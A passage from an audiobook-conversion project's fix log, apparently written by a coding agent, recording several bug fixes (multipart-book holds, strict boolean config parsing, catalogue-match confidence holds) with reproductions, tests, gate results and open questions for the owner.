  unchanged. A huge ordinal is bounded: at most 4 missing numbers are collected.
- `pipeline.process_unit` holds both right after the unsafe-name check, before any audit or
  catalogue call. `listing_error` is held even with `force` (Convert), because the files are not
  all there. `part_gap` is held unless the owner presses **Convert**.
- `advice.py`: new short reason `incomplete_book` / **Disc or part missing** (otherwise the note
  fell through to "Runtime differs"). It has a group sentence and two `explain()` branches
  (unreadable: fix the share, then Check match; gap: add the part, or press Convert).
- `docs/using.md` "Multipart books" describes both holds.

### Tests

New file `tests/test_support2_incomplete_listing.py`, 14 tests. `os.scandir` is patched to fail
an open or a stat, because the sandbox runs as root and `chmod 000` would not fail:
- An unreadable `Disc 2` marks the Disc 1 + Disc 3 unit, and `find_unit()` reports the same
  `listing_error`. An unrelated `Other Book` in the same author folder is not marked.
- One failed stat in Disc 2 keeps its other two tracks and names `Disc 2/02.mp3`.
- A disc whose every entry fails, and a disc whose `is_dir()` fails (os.walk files it as a
  non-directory), both mark the book.
- An unreadable standalone folder is no unit and marks nothing.
- Gap cases: middle disc, first part missing, contiguous from 0 and from 1 (no gap), a huge ordinal.
- `process_unit`: `listing_error` is held for both `force=False` and `force=True`, and `audit_unit` is
  never called. `part_gap` is held without force and reaches the audit with force.
- Advice gives the key, the label and `explain()` copy naming Check match.

Also updated: `test_advice_short_reason` CASES and `test_advice_names_real_buttons` `rendered_copy`
(both cover every advice key and button name). `test_web13_scoped_find`'s `Recorder` now wraps
`units.audio_listing`, which is where the folder reads now go, so its "no other folder read" check
keeps its meaning.

**Fails before, passes after.** The new file run against a `git archive` of base `2ba136a` gave
`Ran 14 tests ... FAILED (failures=2, errors=13)` (both subtests of the advice test fail). At
`15ed246` it is `Ran 14 tests ... OK`.

### Gate (run on `15ed246`, via `/tmp/s2_2026-12-24-support-2_gate.py`)

```
=== suite: python3 -m unittest discover -s tests -q
Ran 4821 tests in 1098.107s

OK
=== exit 0 in 1100s
=== verify-page: VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none
=== exit 0 in 2s
=== ruff gate: ruff check --select E9,F63,F7,F82 .
All checks passed!
=== exit 0 in 0s
=== ruff stats: briefs/tools/ruff_stats_s5.py --base=2ba136a
HEAD working tree: 1046 E501 ... Found 1140 errors.
base 2ba136a:      1046 E501 ... Found 1140 errors.
=== matchbench: python3 -m tests.matchbench
  F decision          would_convert_wrong 0   would_hold_wrong 0   held a wrong pick 0   unverified writes 0
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
GATE: PASS
=== exit 0 in 1s
```

The suite count went from 4807 to 4821, which is the 14 new tests. verify-page printed the usual
`watcher test (tracker) failed: AssertionError` line on stderr, and the suite printed its usual
`watcher test (...) failed` lines from deliberate failure tests. Both are recorded in earlier entries.
Ruff: an earlier run on the pre-amend sha `41120b1` showed 1047 E501, one over base, from a new
`test_advice_short_reason` case. I wrapped that line and amended it into the fix commit. The run
above is on the amended sha and matches base for every rule. No `invalid-syntax` findings.
Matchbench never calls `units.group()` (it scores matches, not grouping), so it shows matching is
unchanged. It does not test this fix. The grouping behaviour is covered by the unit tests above.

### Needs decision

- **Part sets that start above 1** are held as a gap. A set split across parent folders (one
  folder holding `CD 9`-`CD 16`) or a deliberately partial rip waits for **Convert**. I chose the
  safe reading of "the sequence has a gap". If you would rather hold only interior gaps, the change
  is one line in `units._part_gap` (`expected = ordinals[0]`).
- **An unreadable-listing hold is not re-checked on its own.** `held` is a decided status, so after
  the share is fixed the book stays held until **Check match** (the advice says so). To have each
  scan re-check it, the hold needs a flag in its stored details, like the unmeasured hold has
  (`prefetch.refused_unmeasured`). I did not add one.
- **An unreadable folder with no part marker** (a whole standalone book) is not a unit and raises
  no hold or log line, because it has no readable files to convert. It was invisible before too.
  If you want it reported, the placeholder leaves from `discover()` are the place to log it.
- Not changed: every readable library groups exactly as before. A readable part set with a gap
  is now held, which is the one new outcome. A failed stat used to drop a folder; now it holds the
  book instead. Nothing is written to the source.

## 2026-12-24-support-1 — HIGH BUG — Mistyped safety settings enable writes and automatic conversion

Target `pass/wq-2026-12-24-support-1` in `/opt/data/wt-wq-2026-12-24-support-1`, base `8142d85`, fix
commit `463fb96`. Source `review-2026-12-24-support-08b374b.md`. The cited lines resolve at base.
`config.default_bool` returned `raw.strip().lower() in TRUTHY`, so any word outside
`1/true/yes/on` read as **False**. `AUTO_CONVERT` was stored as typed, and both
`Config.auto_tiers` and `effective_auto_tiers` map an unknown tier to `{"HIGH"}`.

### The problem, reproduced at base

- `DRY_RUN=treu` gave `dry_run=False`, so writes were on.
- `WATCH_DRY_RUN=ture` gave `watch_dry_run=False`, so downloads were on.
- `AUTO_CONVERT=of` gave `auto_convert="of"`, so `auto_tiers` was `{"HIGH"}` and HIGH matches
  converted unseen.
- `WEB_ENABLED`, `TRUSTED_PROXY` and `TRACKER_VIP`/`MAM_VIP` went through the same parser.

### What changed

- `config.default_bool(raw, default, name)`: empty means the default. `true/1/yes/on` gives True and
  `false/0/no/off` gives False (the existing `_FALSY`). Case is ignored. Any other value raises
  `RuntimeError("<NAME> is not valid: '<value>' - use true or false (also accepted: 1/0, yes/no, on/off)")`.
  It is raised at load (`CONFIG = Config.from_env()`), the same way `DOWNLOAD_CLIENT`, `IP_UPDATER`
  and `HARDCOVER_EVIDENCE` already stop the start. `TRACKER_VIP` passes the name it was read from,
  so a typo in the deprecated `MAM_VIP` is reported as `MAM_VIP`.
- `config._auto_convert`: `AUTO_CONVERT` must be `high`, `medium` or `off` (empty means `high`, case
  ignored). Anything else raises `AUTO_CONVERT is not valid: '<value>' - use one of high, medium, off`.
- `docs/configuration.md`: a note on the accepted true/false words, and the `AUTO_CONVERT` row now
  says a typo is a startup error.
- Not changed: every valid value parses exactly as before, and empty or unset still means the
  default. Boolean values are not secrets, so the error echoes them (as `_ip_value` does).

### Tests

New file `tests/test_env_safety_values.py`, 7 tests, all through `Config.from_env()`:
- A typo (`treu`, `ture`, `of`, `flase`, `2`, `enabled`, `y`) stops the start for all five
  booleans. The message names the variable, quotes the value and lists the accepted words.
- Every accepted word in every case, plus empty and blank, still parses for all five.
- Unset keeps each default.
- A `MAM_VIP` typo names `MAM_VIP`, and `MAM_VIP=yes` still works.
- An `AUTO_CONVERT` typo (`of`, `hihg`, `med`, `none`, `false`, `all`) stops the start. `HIGH`,
  `MEDIUM`, ` Off ` and empty parse to the right tiers.

**Fails before, passes after.** The new file run against a `git archive` of base `8142d85` gave
`Ran 7 tests ... FAILED (failures=43)`: every typo subtest, the `MAM_VIP` test, and the empty
`AUTO_CONVERT` case, where base kept `""` instead of `high`. At `463fb96` it is `OK`. The related
files (`test_tracker_vip`, `test_tracker_config`, `test_audit_fixes`, `test_host_allowlist` plus the
new one) gave `Ran 96 tests ... OK`.

### Gate (run on `463fb96`, via `/tmp/wq-2026-12-24-support-1_gate.py`)

```
=== python3 -m unittest discover -s tests -q
Ran 4807 tests in 1090.189s

OK
exit 0  (1092 s)
=== VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
exit 0
=== ruff check --select E9,F63,F7,F82 .
All checks passed!
exit 0
```

verify-page also printed the usual `watcher test (tracker) failed: AssertionError` line on stderr.
It is the server logging the verifier's deliberate failing probe, as earlier entries note.

`ruff check . --statistics` gave identical output on HEAD and on a `git archive` of base `8142d85`
(`briefs/tools/ruff_stats_s5.py --base=8142d85`): 1140 findings, including 1046 E501, 26 I001,
20 F401, 16 B905 and 4 F541, with 0 invalid-syntax. No new findings.

`tests.matchbench` was not run. This change does not touch matching, tiering or unit selection:
the valid `AUTO_CONVERT` values map to the same tiers as before.

### Needs decision (owner)

- **An existing setup with a typo will now refuse to start.** A container running today with, say,
  `DRY_RUN=ture` is running with writes on. After this change it stops at startup with the error
  above. That is the expected behaviour in the finding, but release notes should say so. No
  `CHANGELOG.md` entry or version bump was made in this pass.
- **A saved Settings-page tier that is somehow unknown still falls back to HIGH.**
  `effective_auto_tiers()` keeps `mapping.get(tier, {"HIGH"})` for a DB override. Saving already
  checks the value against `SETTING_CHOICES`, so this needs a hand-edited or corrupt DB. The test
  `test_audit_fixes.TestEffectiveAutoTiers.test_unknown_value_falls_back_to_high` pins that
  fallback on purpose. Whether it should fail closed (no auto-convert) instead is your call, so it
  is left unchanged.

---

## 2026-12-23-matching-5 — HIGH MATCH — A candidate contradicted by Audnex can retain HIGH confidence

Target `pass/wq-2026-12-23-matching-5` in `/opt/data/wt-wq-2026-12-23-matching-5`, base `c3190a8`,
fix commit `4575ed5`. Source `review-2026-12-23-matching-339f9b7.md`. The cited lines resolve at base:
`_pick_and_margin` (`matching.py:1581-1598`) replaces a leader Audnex contradicts only
`if backed: best = backed[0]`. With no corroborated rival the contradicted leader stays, and
`grade()` never read `Match.corroborated`, so the margin alone decided the grade.

### The problem, reproduced at base

Folder `Moneyball` by Michael Lewis, two candidates: `Moneyball` (B0EXACT) and `Moneyballing`
(B0NEAR), same author and runtime. The Audnex record for B0EXACT names `The Big Short` by `Someone
Else`, and B0NEAR has no record. At `c3190a8`: pick B0EXACT, `corroborated=False`, margin 0.086,
**HIGH**. With the default `AUTO_CONVERT=high` that converts unseen. The same happens when Audnex
agrees on title and author but gives a runtime 90% shorter.

### What changed

- `matching.grade`: a match with `corroborated is False` is held at **LOW**. It sits beside the other
  explicit-contradiction holds (series conflict, veto and the rest) and comes before the title-only
  HIGH path, so no route to HIGH or MEDIUM skips it.
- `Match.corroboration_note` and `matching.contradicted_note()`: when the final pick is
  contradicted, the note names the ASIN and says Audnex disagrees on title, author or runtime. It ends
  with `NOT_AUTO`. `pipeline.audit_unit` appends it to the audit notes, the same way as `series_conflict`.
- Not changed: `_pick_and_margin` still lets a corroborated close rival take the leader's place.
  An unknown answer (no record, lookup failed, `None`) still holds nothing. Audnex is still only asked
  when a rival is within `CORROBORATION_WINDOW`, so a lone match is never looked up or demoted.
- `tests/matchbench/bench.py`: `grade_with` mirrors the new hold, and `limiting_reasons` reports
  it as `audnex`. `test_matchbench` checks that the mirror matches `grade()`.
- `docs/using.md`: a paragraph on the Audnex tie-break and the new hold.

### Tests

In `tests/test_knockoffs.py::TestCorroboration`:
- `test_a_leader_audnex_contradicts_is_held_when_no_rival_is_backed`: the reproduction above.
  The pick stays B0EXACT, margin ≥ 0.05, the result is LOW with the ASIN in the note, and
  `choose_action` gives `review`.
- `test_a_runtime_contradiction_holds_the_leader_too`: Audnex 60 min against a 10 h catalog runtime
  gives LOW.
- `test_an_unknown_leader_keeps_its_grade`: with no records, `corroborated` is None, the result is
  still HIGH, and the note is empty.
- `test_grade_holds_a_contradicted_pick_at_low`: `grade()` direct. `None` and `True` give HIGH,
  `False` gives LOW, and the title-only HIGH path is held too.

Against an isolated `git archive` of `c3190a8` with the new test file:
`Ran 11 tests … FAILED (failures=3, errors=1)`. The three HIGH→LOW cases fail, and the unknown-leader
case errors only on the new attribute. After the fix, `tests.test_knockoffs`, `test_match_0306`,
`test_matchbench` and `test_series_promotion` give `Ran 155 tests … OK`.

### Match evidence

- `python3 -m tests.matchbench`: `baseline 0 decision change(s), 0 regression(s), 0 score-only drift,
  0 new wrong pick(s)`, `GATE: PASS`.
- LibraForge frozen-pool replay: 3,612 rows from `/opt/data/briefs/l23/full-snap.json`, base `c3190a8`
  against branch `4575ed5`, each from its own git-archive copy, offline, `--jobs 4`. Runner:
  `/opt/data/briefs/tools/wq_2026_12_23_matching_5_lf.py`. Results:
  `/opt/data/briefs/l23/wq-2026-12-23-matching-5/{base,branch}.json`. The snapshot holds 2,635 Audnex
  `books` answers (2,135 real records, 500 empty), so the corroboration path is exercised
  (`wq_2026_12_23_matching_5_snapkeys.py`).

```
| run | rows | C | E | W | N | X | published HIGH | W at HIGH | promoted | replay misses |
| base | 3612 | 2914 | 429 | 91 | 178 | 0 | 2058 | 3 | 128 | 43 |
| branch | 3612 | 2914 | 429 | 91 | 178 | 0 | 2058 | 3 | 128 | 43 |

rows in both: 3612; decisions changed: 0; pools differing: 0
=== rows whose grade / pick / action moved: 0
```

  No real row in the corpus is a contradicted leader without a backed rival, so the hold costs no
  published HIGH there. The 3 W-at-HIGH rows are unchanged, so none of them is this shape. The snapshot dates
  from base `6fccec3`. Both trees replay the same snapshot, so the comparison is fair, but it does not
  measure current catalogue accuracy.

### Gate (run on `4575ed5`, runner `/tmp/wq-2026-12-23-matching-5_gate.py`)

```
===== unittest discover -s tests -q  (exit 0, 1094s)
----------------------------------------------------------------------
Ran 4800 tests in 1092.414s

OK

===== VERIFY_PORT=18099 docs/verify-page.py  (exit 0, 2s)
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
===== ruff check --select E9,F63,F7,F82 .  (exit 0, 0s)
All checks passed!
===== ruff check . --statistics (HEAD)           ===== (base c3190a8)
1046 E501, 26 I001, 20 F401, 16 B905, 15 UP031,  identical on both: Found 1140 errors.
4 F541, 2 UP032, 2 B023, 2 W292, 2 UP037,
2 F811, 2 B007, 1 E741 - 0 invalid-syntax
===== python3 -m tests.matchbench  (exit 0, 1s)
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
GATE: PASS
```

The stderr noise in the suite run (watcher and qBittorrent messages, two `ResourceWarning`s) is
printed by tests that exercise failure paths. It is not a failure: the run ends `OK`. I did not run
the base suite to compare this noise.

### Needs decision

- **Contradiction outranks unknown.** This pass holds the contradicted leader at LOW and keeps it as
  the suggestion. It does **not** promote a close rival Audnex could not check (None) into first place.
  Doing that would let "could not check" beat "checked and wrong", which MATCHING-04 rules out today.
  If the owner wants an unchecked close rival preferred over a contradicted leader, that is a ranking
  change for them to decide.
- **Runtime-only contradiction.** `corroborated()` returns False when Audnex differs from the catalog
  runtime by more than 5% (`CORROBORATION_RUNTIME_TOLERANCE`). This pass holds that case too, because
  it is explicit negative evidence. If the owner sees runtime-only disagreements as catalogue noise,
  the tolerance is the knob to change. No corpus row moved either way.

## 2026-12-23-matching-4 — HIGH MATCH — Weak title numbers can suppress explicit volume contradictions

Target `pass/wq-2026-12-23-matching-4` in `/opt/data/wt-wq-2026-12-23-matching-4`, base `8859cca`,
fix commit `91a4ba3`. Source `review-2026-12-23-matching-339f9b7.md`. The cited lines resolve at base:
`position_conflict` (`matching.py:362-372`) merged each side's explicit and weak positions
(`q, c = q_strong | q_weak, c_strong | c_weak`) before it tested for overlap.

### The problem, reproduced at base

Folder `Avery Writer/Book 2 - The Year 99` and one catalog candidate: `The Year 99`, sequence `3`,
same author and runtime. The folder reads as explicit {2} plus weak {99}, and the catalog as explicit
{3} plus weak {99}. The shared `99` makes the merged sets overlap, so there was no veto. At `8859cca`
the new test fails with `('B0SYNY0003', 'HIGH') != ('B0SYNY0003', 'LOW')` and `'veto': ''`. With the
default `AUTO_CONVERT=high`, Book 3 would have been converted unseen for a Book 2 folder.

### What changed

- `matching.position_conflict`: when **both** sides state a position explicitly, only the explicit
  positions are compared. When only one side does, the old rule still applies (explicit plus weak on
  both sides, no position in common). Weak evidence is used only where explicit evidence is missing,
  and nothing new is vetoed when the catalog has no explicit position. The docstring says so.
- No other code changed. The veto's existing consumers (ranking below non-vetoed candidates, no
  corroboration into first place, LOW if it still wins) handle the new veto unchanged.

### Tests

`tests/test_match_m1b.py::TestMatching01SeriesPosition::test_a_shared_title_number_never_cancels_an_explicit_contradiction`:
- `Book 2 - The Year 99` against `The Year 99` with sequence 3: LOW, and the veto names Book 3 and
  Book 2 but not 99. This fails at base (HIGH, no veto).
- `Book 3 - The Year 99` against the same product: no veto.
- `Book 2 - The Year 99` against `The Year 99` with no sequence (only one side explicit): no veto, the
  same as base.

`python3 -m unittest tests.test_match_m1b -q`: base `Ran 9 tests … FAILED (failures=1)`, after
`Ran 9 tests … OK`.

### Match evidence

- `python3 -m tests.matchbench` (123 real rows and 55 adversarial cases, frozen catalog, 0 missing):
  `baseline 0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)` and
  `GATE: PASS`. The trusted pick rate is unchanged at 32/40, and wrong@HIGH on the corpus is 0.
- LibraForge frozen-pool replay: 3,612 rows, `/opt/data/briefs/l23/full-snap.json`, base `8859cca` and
  branch `91a4ba3`, each run from its own git-archive copy, offline, `--jobs 4`. Runner:
  `/opt/data/briefs/tools/wq_2026_12_23_matching_4_lf.py`. Results:
  `/opt/data/briefs/l23/wq-2026-12-23-matching-4/{base,branch}.json`.

```
| run | rows | C | E | W | N | X | published HIGH | W at HIGH | promoted | replay misses |
| base | 3612 | 2914 | 429 | 91 | 178 | 0 | 2058 | 3 | 128 | 43 |
| branch | 3612 | 2914 | 429 | 91 | 178 | 0 | 2058 | 3 | 128 | 43 |

rows in both: 3612; decisions changed: 0; pools differing: 0
```

  The 43 replay misses are the known count for this snapshot. The snapshot dates from base `6fccec3`.
  Both trees replay the same snapshot, so the comparison is fair, but it is not current catalogue
  accuracy.

### Gate output (tree at `91a4ba3`, plus this FIXES.md)

```
$ python3 -m unittest discover -s tests -q
----------------------------------------------------------------------
Ran 4796 tests in 1151.256s

OK
(background task exit code 0; 4795 at the previous pass + the 1 new test)

$ VERIFY_PORT=18099 python3 docs/verify-page.py      # VERIFY_PORT set in-process via runpy
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .                # ruff 0.17.4, ~/.local/bin/ruff via runner
All checks passed!
exit 0

$ ruff check . --statistics                          # HEAD vs base 8859cca, identical
1046 E501, 26 I001, 20 F401, 16 B905, 15 UP031, 4 F541, 2 UP032, 2 B023, 2 W292, 2 UP037, 2 F811,
2 B007, 1 E741 - Found 1140 errors - both trees; no invalid-syntax

$ python3 -m tests.matchbench
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

Runners (outside the worktree, written for this pass): `/opt/data/briefs/tools/wq_2026_12_23_matching_4_gate.py`
(`ruff` / `verify`) and `wq_2026_12_23_matching_4_lf.py` (the LibraForge replay).

### Not run

- random200 base-vs-branch replay. It has no committed snapshot and would need a new live run of about
  50 minutes. The bench and the 3,612-row frozen pool both show 0 decision changes.

### Needs decision

- **Same defect in the acquisition path, not fixed here.** `tracker.wrong_product`
  (`audiobind/tracker.py`, the `q, c = q_strong | q_weak, c_strong | c_weak` line) copies the old rule
  for wishlist results, and its docstring says "Same rule as matching.position_conflict". Checked at
  `91a4ba3`: for the row `{'title': 'The Year 99', 'sequence': '2'}`, `wrong_product(row, 'Book 3 -
  The Year 99')` returns `''` (accepted). The shared 99 hides the explicit Book 3 against Book 2.
  (`'The Year 99 Book 3'` is already rejected, because there the trailing 3 replaces the 99 as the
  weak number.)
  That docstring is now out of date. The finding cites only `matching.py`, and the tracker decides what
  gets downloaded. Applying the same two-line change there is a separate finding for the owner to
  approve.

## 2026-12-23-matching-3 — HIGH MATCH — Explicitly contradictory series membership can score HIGH

Target `pass/wq-2026-12-23-matching-3` in `/opt/data/wt-wq-2026-12-23-matching-3`, base `d6d3caa`.
Source `review-2026-12-23-matching-339f9b7.md`. The cited lines resolve at base: `_series_promotion`
in `matching.py:1052-1066` only looks at a series contradiction when another candidate agrees
(`if not agreeing: return None`), so a contradicted pick that has no agreeing rival is never held.

### The problem, reproduced at base

Folder `Mark Arrows/12 Miles Below/Book 1 - The Frozen Realm` (series_guess `12 Miles Below`), with one
catalog candidate: `The Frozen Realm`, Mark Arrows, series `Twelve Leagues Under` Book 1, 14.5 h, and
files of 14.5 h. At `d6d3caa`:

```
B0OTHER001 HIGH 1.0 1.0 ''        # asin, confidence, score, margin, series_promotion
```

At HIGH the default `AUTO_CONVERT=high` converts it unseen.

### What changed

- `catalog.Product.series_names`: every series title the catalog lists, in order (`series` stays the
  first). The catalog does not keep that order stable between requests, so a check that read only
  `series` would hold a multi-series book at LOW on some requests and not others.
- `matching.series_conflict(series_guess, product)`: a new check that runs on every searched match,
  whether or not anything was promoted. It returns a note when the folder names a series, the catalog
  lists the pick in at least one series, and **none** of those series is the folder's. Saying nothing
  is not a contradiction: no series on either side means no conflict. The comparison uses only the
  name's distinctive words. Generic words (`series`, `novel`, `collection`, `book`, articles …),
  numbers and the product's author names are dropped. Two names count as one series when one word set
  contains the other, or when their `sim` is at least `SERIES_CONFLICT_SIM` (0.85). `_series_key`, which
  promotion uses, is unchanged.
- `Match.series_conflict` holds that note, and `grade()` returns LOW when it is set. The note ends with
  `NOT_AUTO`, so the pipeline's forced-convert rewrite still applies.
- `pipeline.audit_unit` adds the note to `audit.notes`, so the row shows the reason.
- `tests/matchbench/bench.py`: `grade_with` (the mutate mirror) and `limiting_reasons` now know the new
  field. Without it the bench would report "LOW with no reason shown".
- `docs/using.md`: one paragraph on the new hold.

The first draft compared `_series_key` strings exactly. The match bench failed it with 5 regressions:
`The Lincoln Lawyer Collection - Michael Connelly/01…05` (folder series) against the catalog's
`A Lincoln Lawyer Novel`, all correct picks, went HIGH → LOW. That is why the check compares
distinctive words. Those rows are now unit-test cases.

### Tests

`tests/test_series_promotion.py::TestSeriesConflictGate`, 7 tests:
- The reproduction above is now LOW, the note names both series, and the note ends with `NOT_AUTO`.
- The same pick in the folder's series (`12 Miles Below Series`) still grades HIGH.
- A catalog entry with no series still grades HIGH. So does a folder that names no series.
- A multi-series `from_audible` record whose *second* series is the folder's grades HIGH, and
  `series_names` carries both titles.
- Spelling variants agree: Reacher / Jack Reacher (both ways), with or without "The", the (Spanish)
  suffix, the Lincoln Lawyer pair, and a folder with nothing distinctive left in its name.
- `grade()` holds `series_conflict` at LOW whatever the numbers.

At base these fail: the new names do not exist, and the reproduction grades HIGH as shown above.

### Gate output (final tree, code identical to the commit)

```
$ python3 -m unittest discover -s tests -q
----------------------------------------------------------------------
Ran 4795 tests in 1156.173s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py      # VERIFY_PORT set in-process via runpy
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ python3 -m tests.matchbench
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
exit 0

$ python3 -m unittest tests.test_series_promotion tests.test_matchbench -q
Ran 89 tests in 26.347s

OK

$ ruff check --select E9,F63,F7,F82 .
/bin/bash: line 1: ruff: command not found
```

**ruff was not run.** It is not installed in this sandbox (`which ruff` and `python3 -m ruff` both
fail), and the stats helper in `/opt/data/briefs/tools` is outside the worktree, which this session
cannot reach. Substitute evidence: `python3 -m py_compile` on all five changed `.py` files succeeds
(this covers the E9 syntax class), and no added line exceeds 110 columns. The new code adds no
imports (`sim` and `norm` were already imported) and no f-string without placeholders.

### Not run

- The LibraForge frozen-pool replay (3,612 rows) and the random200 base-vs-branch replay. Both
  harnesses and the snapshot live under `/opt/data/briefs`, outside the worktree, and access there was
  blocked. random200 has no committed snapshot, so it would need a new live run. The match bench
  covers the real library corpus and the adversarial set. This check can only lower a grade, never
  change a pick, so the risk is correct books held at LOW (false holds), not wrong conversions. A
  frozen-pool replay is what would count those.

### Needs decision

- **How loose the name comparison is.** The generic-word list, dropping author names, the subset rule
  and the 0.85 similarity are judgement calls made to clear the Lincoln Lawyer rows. Looser means
  fewer false holds but more real conflicts missed. The owner should confirm or tighten them,
  preferably after a frozen-pool replay counts the false holds.
- **Hold only, no reranking.** A conflicted pick is held at LOW but keeps first place when no rival
  meets promotion's full corroboration. Ranking a series-agreeing rival above it, or rejecting the
  pick outright, would change which book is chosen. That is an owner call.
- **Seen but not fixed (separate defect):** `position_conflict` (`veto`) reads `Product.sequence`,
  which is the position in the *first* series only. A multi-series book whose first series lists
  another number (for example `Cosmere` Book 3 versus the folder's `Stormlight Archive` Book 1) is
  vetoed to LOW, and because the series order is unstable, only on some requests. I found this while
  writing the multi-series test, whose fixture now uses the same position in both series. Not fixed
  here because it is a separate defect.

## 2026-12-23-matching-2 — HIGH BUG — Embedded-tag retry bypasses the abandoned-pin conversion safeguard

Target `pass/wq-2026-12-23-matching-2` in `/opt/data/wt-wq-2026-12-23-matching-2`, base `90e73e2`.
Source `review-2026-12-23-matching-339f9b7.md`. The cited lines resolve at base: `matching.match_unit`
sets `match.pin_abandoned = asin_override` at `matching.py:664-666`, and `audit_unit` replaces the
whole match at `pipeline.py:303-306` (`audit.match = embedded`).

### The problem, reproduced at base

An owner pins an ASIN on an **ingest** unit, and the pin has no catalog data on `PIN_GIVE_UP_AFTER` (3)
checks in a row. `match_unit` then searches normally and marks the result `pin_abandoned`. Because
`searched` is true, an ingest folder whose name matched NONE or LOW gets the embedded-tag retry. That
retry calls `match_unit` without the pin, so its `Match` has `pin_abandoned == ""`. When it is better,
it replaces `audit.match`, and the flag is lost. This had three effects:

- The auto-convert guard in `_process_unit` (`and not audit.match.pin_abandoned`) passed, so a
  HIGH/MEDIUM tag match was **converted unseen**, possibly as a different edition from the one the
  owner asked for.
- `record_pin_failure` was skipped. The match had neither `asin_pin_failed` nor `pin_abandoned`, so the
  failure count stopped climbing.
- The stored detail had `asin_pin_abandoned: ""`, so the panel lost the evidence. The "ASIN … you
  set had no catalog data" note was still written.

### What changed

- `pipeline.audit_unit`: when the embedded match replaces the folder match, it takes over the folder
  match's abandonment first (`embedded.pin_abandoned = abandoned`). This keeps the hold, the
  failure count and the panel field across the replacement.
- `pipeline._process_unit`: added an independent hold, `owner_pin_unused = bool(asin_override and
  not pin_source and not audit.match.asin_override)`. If the owner set a pin and the final match did
  not come from that pin, the auto-convert branch is skipped, whatever flags the match carries.
  This is the "enforce the hold independently of candidate selection" half of the brief. Today the
  only owner-pin paths are a live pin (`asin_override=True`), a dead pin (no product, so nothing
  converts) and an abandoned pin, so this only ever holds what `pin_abandoned` already meant to hold.
  `force` (Convert anyway) is checked earlier and is unchanged. Download pins (`pin_source`) are
  excluded and keep their own provenance guards.
- `tests/matchbench/bench.py` `run_unit` mirrors the audit's embedded retry, so it carries the flag the
  same way. Without this, the bench would decide differently from the pipeline on this path.
- No docs change. None of the docs describe the dead-pin give-up rule. The unit's own note already
  said "ASIN … you set had no catalog data on 3 checks in a row - matched without it, not converted
  automatically" on this path, even though the unit *was* converted. The fix makes the note true.

Tests (in `tests/test_match_batch4.py`, new `TestAbandonedPinSurvivesTheEmbeddedRetry`, an ingest unit whose
release name finds nothing while its tags find DUNE at HIGH, in an auto tier):
- `test_embedded_match_after_abandonment_is_never_auto_converted`: two blocked checks, then the
  third abandons the pin. The embedded match replaces the folder match (`name_source == "embedded"`,
  HIGH), still carries `pin_abandoned == DEAD`, stores `asin_pin_abandoned == DEAD`, is not
  converted, ends in `review`, and the failure count is 3.
- `test_hold_does_not_depend_on_the_match_carrying_the_flag`: `audit_unit` is wrapped to strip
  `pin_abandoned` from the final match. The unit is still not converted and ends in `review`, held by
  `owner_pin_unused` alone.

Before the fix (code change reverted, new tests kept):

```
FAIL: test_embedded_match_after_abandonment_is_never_auto_converted
AssertionError: '' != 'B0DEADPIN1'
FAIL: test_hold_does_not_depend_on_the_match_carrying_the_flag
AssertionError: Lists differ: ['B002V1OF70'] != []
Ran 12 tests in 0.168s
FAILED (failures=2)
```

The second failure is the bug itself: DUNE (`B002V1OF70`) was auto-converted after the owner's pin
was abandoned.

After:

```
$ python3 -m unittest tests.test_match_batch4 tests.test_matchbench tests.test_stale_note
Ran 79 tests in 24.776s
OK
```

### Gate

Run on the working tree containing exactly this commit's change (base `90e73e2` + the fix):

```
$ python3 -m unittest discover -s tests -q
...
Ran 4788 tests in 1138.096s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py      (port set in-process via runpy)
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .                (~/.local/bin/ruff 0.17.4, via a runner script)
All checks passed!
exit 0
```

Match bench (required because the change affects tiering and auto-conversion decisions):

```
$ python3 -m tests.matchbench
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
```

`ruff` is not on PATH in this sandbox. I ran the binary at `~/.local/bin/ruff` (0.17.4) through
`briefs/tools/ruff_stats_s5.py --base=HEAD`. The working tree and base give identical statistics:
1140 findings, 1046 E501, 26 I001, 20 F401, 16 B905, and the same counts for every other rule. There
are no `invalid-syntax` findings.

### Needs decision

- No matchbench case covers this exact path (an abandoned pin, then an embedded-tag replacement). The
  existing `adv:pin_abandoned_never_converts` case is a library folder. A bench case needs labelled
  provenance under `docs/match-testing.md`, so I have not added one. If you want one, it could be an
  ingest row with junk folder names, tags that resolve HIGH, `asin_override` pinned to a dead ASIN,
  `pin_failures=2`, and the expected decision `review`. Today the unit test above guards it.

## 2026-12-19-web-15 — LOW BUG — An excessively large page number crashes the library request

Target `pass/wq-2026-12-19-web-15` in `/opt/data/wt-wq-2026-12-19-web-15`, base `acaaf33`.
Source `review-2026-12-19-web-5c9f92d.md`. The brief's line numbers had drifted. At base the code is
in `web.render` at `web.py:11602-11611` (`page = max(1, int(page))`, then
`offset=(page - 1) * MAX_ROWS` before the `page > pages` correction) and the SQL in
